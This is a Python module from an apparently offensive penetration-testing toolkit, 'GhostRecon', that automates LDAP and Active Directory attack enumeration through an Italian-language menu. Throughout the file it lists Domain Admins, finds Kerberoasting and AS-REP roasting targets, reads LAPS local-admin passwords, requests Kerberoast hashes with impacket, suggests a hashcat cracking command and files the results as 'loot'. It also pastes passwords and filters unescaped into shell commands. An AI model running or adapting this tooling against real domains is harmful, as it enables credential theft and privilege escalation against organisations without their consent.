# -*- coding: utf-8 -*-
"""
ldap_enum.py — GhostRecon
LDAP/AD enumeration: ldapsearch, python queries, AD objects, GPO, ACLs.
"""

import re
import subprocess
from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, now_ts


def menu_ldap(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db
    domain    = session.domain or ""

    print_module_banner(
        "LDAP / AD ENUMERATION",
        f"GhostRecon · target: {target_ip}",
        color=Y
    )

    if not domain:
        domain = ask_string("Dominio AD (es. corp.local o CORP)")
        session.domain = domain

    # DC base DN
    dc_parts = domain.split(".")
    base_dn  = ",".join(f"DC={p}" for p in dc_parts) if "." in domain else f"DC={domain}"
    info(f"Base DN: {C}{base_dn}{RST}")

    creds = _ask_ldap_creds(session, domain)
    user, pwd, hash_val = creds

    opts = [
        ("ldapsearch — Rootdse",      "Info base DC: versione, functionalLevel",   ""),
        ("ldapsearch — Utenti",       "Tutti gli utenti AD + attributi",           ""),
        ("ldapsearch — Gruppi",       "Tutti i gruppi AD + membri",                ""),
        ("ldapsearch — Computer",     "Tutti i computer AD",                       ""),
        ("ldapsearch — Domain Admins","Membri del gruppo Domain Admins",           ""),
        ("ldapsearch — SPNs",         "Service Principal Names (Kerberoasting)",   "new"),
        ("ldapsearch — AS-REP users", "Utenti senza pre-auth (AS-REP Roasting)",  "new"),
        ("ldapsearch — Password Policy","Policy password dominio",                 ""),
        ("ldapsearch — LAPS",         "Attributi LAPS (password admin locale)",   "new"),
        ("ldapsearch — Custom query", "Query LDAP personalizzata",                 ""),
        ("windapsearch",              "windapsearch — AD enum automatizzata",      "new"),
        ("ldapdomaindump",            "Dump completo AD in JSON/HTML",             "new"),
        ("impacket GetADUsers",       "AD Users via impacket",                    "new"),
        ("impacket GetUserSPNs",      "SPN dump per Kerberoasting",               "new"),
    ]

    while True:
        print_menu("LDAP ENUM", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _ldap_rootdse(target_ip, base_dn, user, pwd, out_dir, db)
        elif choice == 2:
            users = _ldap_users(target_ip, base_dn, user, pwd, out_dir, db)
            for u in users:
                session.add_credential(u, service="ldap/ad", domain=domain)
        elif choice == 3:
            _ldap_groups(target_ip, base_dn, user, pwd, out_dir, db)
        elif choice == 4:
            _ldap_computers(target_ip, base_dn, user, pwd, out_dir, db)
        elif choice == 5:
            _ldap_domain_admins(target_ip, base_dn, user, pwd, domain, out_dir, db)
        elif choice == 6:
            spns = _ldap_spns(target_ip, base_dn, user, pwd, out_dir, db)
            if spns:
                tip("SPNs trovati → usa menu Kerberos per Kerberoasting!")
        elif choice == 7:
            asrep = _ldap_asrep(target_ip, base_dn, user, pwd, out_dir, db)
            if asrep:
                tip("Utenti AS-REP trovati → usa menu Kerberos per AS-REP Roasting!")
        elif choice == 8:
            _ldap_pwd_policy(target_ip, base_dn, user, pwd, out_dir, db)
        elif choice == 9:
            _ldap_laps(target_ip, base_dn, user, pwd, out_dir, db)
        elif choice == 10:
            _ldap_custom(target_ip, base_dn, user, pwd, out_dir)
        elif choice == 11:
            _windapsearch(target_ip, domain, user, pwd, out_dir, db, jobs)
        elif choice == 12:
            _ldapdomaindump(target_ip, base_dn, user, pwd, out_dir, db, jobs)
        elif choice == 13:
            _impacket_getadusers(target_ip, domain, user, pwd, out_dir, db)
        elif choice == 14:
            spns = _impacket_getuserspns(target_ip, domain, user, pwd, out_dir, db)
        pause()


def _ask_ldap_creds(session, domain) -> tuple:
    if session.usernames and session.passwords:
        u, p = session.usernames[0], session.passwords[0]
        if ask_yes_no(f"Usare credenziali sessione ({u})?", default=True):
            return u, p, None
    use_anon = ask_yes_no("Tentare LDAP anonimo?", default=True)
    if use_anon:
        return "", "", None
    u = ask_string("Username LDAP (es. user o DOMAIN\\user)")
    p = ask_string("Password")
    return u, p, None


def _ldap_search(target_ip, base_dn, user, pwd, search_filter,
                 attributes="*", scope="sub") -> tuple:
    """Wrapper ldapsearch. Ritorna (output, returncode)."""
    if user:
        bind = f"-D '{user}' -w '{pwd}'"
    else:
        bind = "-x"  # anonymous

    cmd = (f"ldapsearch -H ldap://{target_ip} {bind} "
           f"-b '{base_dn}' -s {scope} '{search_filter}' {attributes} 2>&1")
    return run(cmd, timeout=60)


def _ldap_rootdse(target_ip, base_dn, user, pwd, out_dir, db):
    section("ldapsearch — Root DSE")
    out, _, rc = run(
        f"ldapsearch -H ldap://{target_ip} -x -s base "
        f"-b '' 'objectclass=*' 2>&1", timeout=30
    )
    print(out[:3000])
    save_output(out_dir, "ldap_rootdse.txt", out)

    # Estrai info interessanti
    for attr in ["defaultNamingContext", "forestFunctionality",
                 "domainFunctionality", "dnsHostName", "serverName"]:
        m = re.search(rf"{attr}:\s*(.+)", out, re.IGNORECASE)
        if m:
            found(f"{attr}: {C}{m.group(1).strip()}{RST}")
    if db:
        db.log_action("ldap", "rootdse", target_ip, target_ip)


def _ldap_users(target_ip, base_dn, user, pwd, out_dir, db) -> list:
    section("ldapsearch — AD Users")
    attrs = "sAMAccountName userPrincipalName memberOf description pwdLastSet userAccountControl"
    out, _, rc = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(objectClass=user)", attrs
    )
    save_output(out_dir, "ldap_users.txt", out)

    users = re.findall(r"sAMAccountName:\s*(\S+)", out)
    upns  = re.findall(r"userPrincipalName:\s*(\S+)", out)

    if users:
        found(f"Utenti AD trovati: {len(users)}")
        for u in users[:20]:
            ok(f"  {M}{u}{RST}")
        if len(users) > 20:
            info(f"  ... e altri {len(users)-20}")
        save_output(out_dir, "ldap_users_list.txt", "\n".join(users))
        if db:
            for u in users:
                db.add_cred("ldap/ad", username=u, host_ip=target_ip)
    return users


def _ldap_groups(target_ip, base_dn, user, pwd, out_dir, db):
    section("ldapsearch — AD Groups")
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(objectClass=group)", "cn member description"
    )
    save_output(out_dir, "ldap_groups.txt", out)
    groups = re.findall(r"cn:\s*(.+)", out)
    if groups:
        found(f"Gruppi trovati: {len(groups)}")
        privileged = ["Domain Admins", "Enterprise Admins", "Schema Admins",
                      "Administrators", "Backup Operators", "Account Operators"]
        for g in groups:
            if any(p.lower() in g.lower() for p in privileged):
                found(f"  {R}[PRIVILEGED]{RST} {Y}{g}{RST}")
            else:
                ok(f"  {DIM}{g}{RST}")


def _ldap_computers(target_ip, base_dn, user, pwd, out_dir, db):
    section("ldapsearch — AD Computers")
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(objectClass=computer)", "cn dNSHostName operatingSystem"
    )
    save_output(out_dir, "ldap_computers.txt", out)
    computers = re.findall(r"dNSHostName:\s*(\S+)", out)
    if computers:
        found(f"Computer AD trovati: {len(computers)}")
        for c in computers:
            ok(f"  {C}{c}{RST}")


def _ldap_domain_admins(target_ip, base_dn, user, pwd, domain, out_dir, db):
    section("ldapsearch — Domain Admins")
    filter_da = f"(&(objectClass=user)(memberOf=CN=Domain Admins,CN=Users,{base_dn}))"
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        filter_da, "sAMAccountName"
    )
    save_output(out_dir, "ldap_domain_admins.txt", out)
    admins = re.findall(r"sAMAccountName:\s*(\S+)", out)
    if admins:
        found(f"Domain Admins trovati: {admins}")
        from modules.output.ui import alert_critical
        alert_critical("Domain Admin accounts", f"Trovati: {', '.join(admins)}")
        if db:
            for a in admins:
                db.add_loot("ad_admin", a, host_ip=target_ip, notes="Domain Admin")
    return admins


def _ldap_spns(target_ip, base_dn, user, pwd, out_dir, db) -> list:
    section("ldapsearch — Service Principal Names (Kerberoasting)")
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(&(objectClass=user)(servicePrincipalName=*))",
        "sAMAccountName servicePrincipalName"
    )
    save_output(out_dir, "ldap_spns.txt", out)
    users_with_spn = re.findall(r"sAMAccountName:\s*(\S+)", out)
    spns = re.findall(r"servicePrincipalName:\s*(\S+)", out)
    if spns:
        found(f"SPNs trovati: {len(spns)} — candidati Kerberoasting!")
        for u, s in zip(users_with_spn, spns):
            ok(f"  {Y}{u}{RST} → {s}")
        save_output(out_dir, "kerberoast_targets.txt", "\n".join(users_with_spn))
        if db:
            db.add_loot("kerberoast_targets", "spn_users",
                        content="\n".join(spns), host_ip=target_ip)
    return users_with_spn


def _ldap_asrep(target_ip, base_dn, user, pwd, out_dir, db) -> list:
    section("ldapsearch — AS-REP Roasting Targets")
    # userAccountControl flag 4194304 = DONT_REQ_PREAUTH
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))",
        "sAMAccountName"
    )
    save_output(out_dir, "ldap_asrep_users.txt", out)
    users = re.findall(r"sAMAccountName:\s*(\S+)", out)
    if users:
        found(f"Utenti AS-REP Roastable: {users}")
        save_output(out_dir, "asrep_targets.txt", "\n".join(users))
        if db:
            db.add_loot("asrep_targets", "asrep_users",
                        content="\n".join(users), host_ip=target_ip)
    else:
        info("Nessun utente senza pre-autenticazione Kerberos trovato.")
    return users


def _ldap_pwd_policy(target_ip, base_dn, user, pwd, out_dir, db):
    section("ldapsearch — Password Policy")
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(objectClass=domain)",
        "maxPwdAge minPwdAge minPwdLength pwdHistoryLength lockoutThreshold"
    )
    save_output(out_dir, "ldap_pwd_policy.txt", out)
    attrs = {
        "minPwdLength": "Min length",
        "lockoutThreshold": "Lockout threshold",
        "pwdHistoryLength": "History",
    }
    for attr, label in attrs.items():
        m = re.search(rf"{attr}:\s*(\S+)", out, re.IGNORECASE)
        if m:
            val = m.group(1)
            if attr == "lockoutThreshold" and val == "0":
                found(f"{label}: {R}0 (nessun lockout — spray possibile!){RST}")
            else:
                info(f"{label}: {C}{val}{RST}")


def _ldap_laps(target_ip, base_dn, user, pwd, out_dir, db):
    section("ldapsearch — LAPS (Local Admin Password Solution)")
    out, _, _ = _ldap_search(
        target_ip, base_dn, user, pwd,
        "(objectClass=computer)", "ms-MCS-AdmPwd ms-MCS-AdmPwdExpirationTime cn"
    )
    save_output(out_dir, "ldap_laps.txt", out)
    passwords = re.findall(r"ms-MCS-AdmPwd:\s*(\S+)", out)
    computers = re.findall(r"cn:\s*(\S+)", out)
    if passwords:
        found(f"Password LAPS trovate: {len(passwords)}")
        for c, p in zip(computers, passwords):
            ok(f"  {G}{c}{RST} → {Y}{p}{RST}")
            if db:
                db.add_cred("laps", username="Administrator", password=p,
                             host_ip=target_ip, notes=f"computer: {c}")
    else:
        info("Nessuna password LAPS leggibile (permessi insufficienti o LAPS non attivo).")


def _ldap_custom(target_ip, base_dn, user, pwd, out_dir):
    section("ldapsearch — Query Personalizzata")
    tip("Esempi filtri LDAP:")
    examples = [
        "(objectClass=*)",
        "(&(objectClass=user)(adminCount=1))",
        "(objectClass=trustedDomain)",
        "(&(objectClass=user)(description=*))",
        "(objectClass=container)",
    ]
    for e in examples:
        print(f"  {DIM}{e}{RST}")
    search_filter = ask_string("Filtro LDAP")
    attrs = ask_string("Attributi (es. cn,mail o * per tutti)", default="*")
    out, _, _ = _ldap_search(target_ip, base_dn, user, pwd, search_filter, attrs)
    print(out[:5000])
    save_output(out_dir, "ldap_custom.txt", out)


def _windapsearch(target_ip, domain, user, pwd, out_dir, db, jobs):
    section("windapsearch — Automated AD Enum")
    if not tool_ok("windapsearch"):
        warn("windapsearch non trovato. Installa: https://github.com/ropnop/windapsearch")
        return
    cred_flag = f"-d {domain} -u '{user}' -p '{pwd}'" if user else f"-d {domain} --full"
    modules_list = [
        ("users", "Tutti gli utenti"),
        ("groups", "Tutti i gruppi"),
        ("computers", "Tutti i computer"),
        ("privileged-users", "Utenti privilegiati"),
        ("gpos", "Group Policy Objects"),
    ]
    print_menu("windapsearch moduli", modules_list, back=False)
    sel = ask_multi_choice("Seleziona", modules_list)
    for s in sel:
        mod = modules_list[s-1][0]
        cmd = f"windapsearch {cred_flag} -m {mod} 2>&1"
        info(f"Comando: {Y}{cmd}{RST}")
        out, _ = run_live(cmd, timeout=120)
        save_output(out_dir, f"ldap_windapsearch_{mod}.txt", out)
    if db:
        db.log_action("ldap", "windapsearch", domain, target_ip)


def _ldapdomaindump(target_ip, base_dn, user, pwd, out_dir, db, jobs):
    section("ldapdomaindump — Full AD Dump")
    if not tool_ok("ldapdomaindump"):
        warn("ldapdomaindump non trovato. Installa: pip install ldapdomaindump")
        return
    dump_dir = out_dir / "ldap_dump"
    dump_dir.mkdir(exist_ok=True)
    cred_flag = f"-u '{user}' -p '{pwd}'" if user else "--no-password"
    cmd = f"ldapdomaindump ldap://{target_ip} {cred_flag} -o {dump_dir} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    if jobs and ask_yes_no("Eseguire in background?", default=True):
        jobs.submit("ldapdomaindump", cmd, dump_dir / "output.txt", timeout=300)
        return
    run_live(cmd, timeout=300)
    ok(f"Dump salvato in: {dump_dir}/")
    tip(f"Apri {dump_dir}/domain_users.html nel browser")


def _impacket_getadusers(target_ip, domain, user, pwd, out_dir, db):
    section("impacket — GetADUsers")
    tool = "GetADUsers.py" if tool_ok("GetADUsers.py") else "impacket-GetADUsers"
    if not tool_ok(tool):
        warn("GetADUsers non trovato. Installa: pip install impacket")
        return
    cred_str = f"{domain}/{user}:{pwd}@{target_ip}" if user else f"{domain}/@{target_ip}"
    cmd = f"{tool} -all {cred_str} 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=60)
    save_output(out_dir, "ldap_impacket_adusers.txt", output)
    users = re.findall(r"\|([^|]+)\|", output)
    if users:
        found(f"Utenti trovati: {len(users)}")


def _impacket_getuserspns(target_ip, domain, user, pwd, out_dir, db) -> list:
    section("impacket — GetUserSPNs (Kerberoasting)")
    tool = "GetUserSPNs.py" if tool_ok("GetUserSPNs.py") else "impacket-GetUserSPNs"
    if not tool_ok(tool):
        warn("GetUserSPNs non trovato.")
        return []
    cred_str = f"{domain}/{user}:{pwd}@{target_ip}"
    cmd = f"{tool} {cred_str} -request -outputfile {out_dir}/kerberoast_hashes.txt 2>&1"
    info(f"Comando: {Y}{cmd}{RST}")
    output, _ = run_live(cmd, timeout=120)
    hash_file = out_dir / "kerberoast_hashes.txt"
    if hash_file.exists() and hash_file.stat().st_size > 0:
        found("Hash Kerberoast ottenuti! Avvia hashcat/john per cracking.")
        tip(f"hashcat -m 13100 {hash_file} /usr/share/wordlists/rockyou.txt")
        if db:
            db.add_loot("kerberoast_hash", "kerberoast_hashes.txt",
                        file_path=str(hash_file), host_ip=target_ip)
    return []


def ask_multi_choice(prompt, options):
    """Helper multi-select."""
    from modules.output.ui import ask_string
    raw = ask_string(f"{prompt} (es: 1,3 oppure 'all')", allow_empty=True)
    if not raw or raw.lower() == "all":
        return list(range(1, len(options)+1))
    sel = []
    for p in raw.split(","):
        try:
            v = int(p.strip())
            if 1 <= v <= len(options):
                sel.append(v)
        except ValueError:
            pass
    return sel
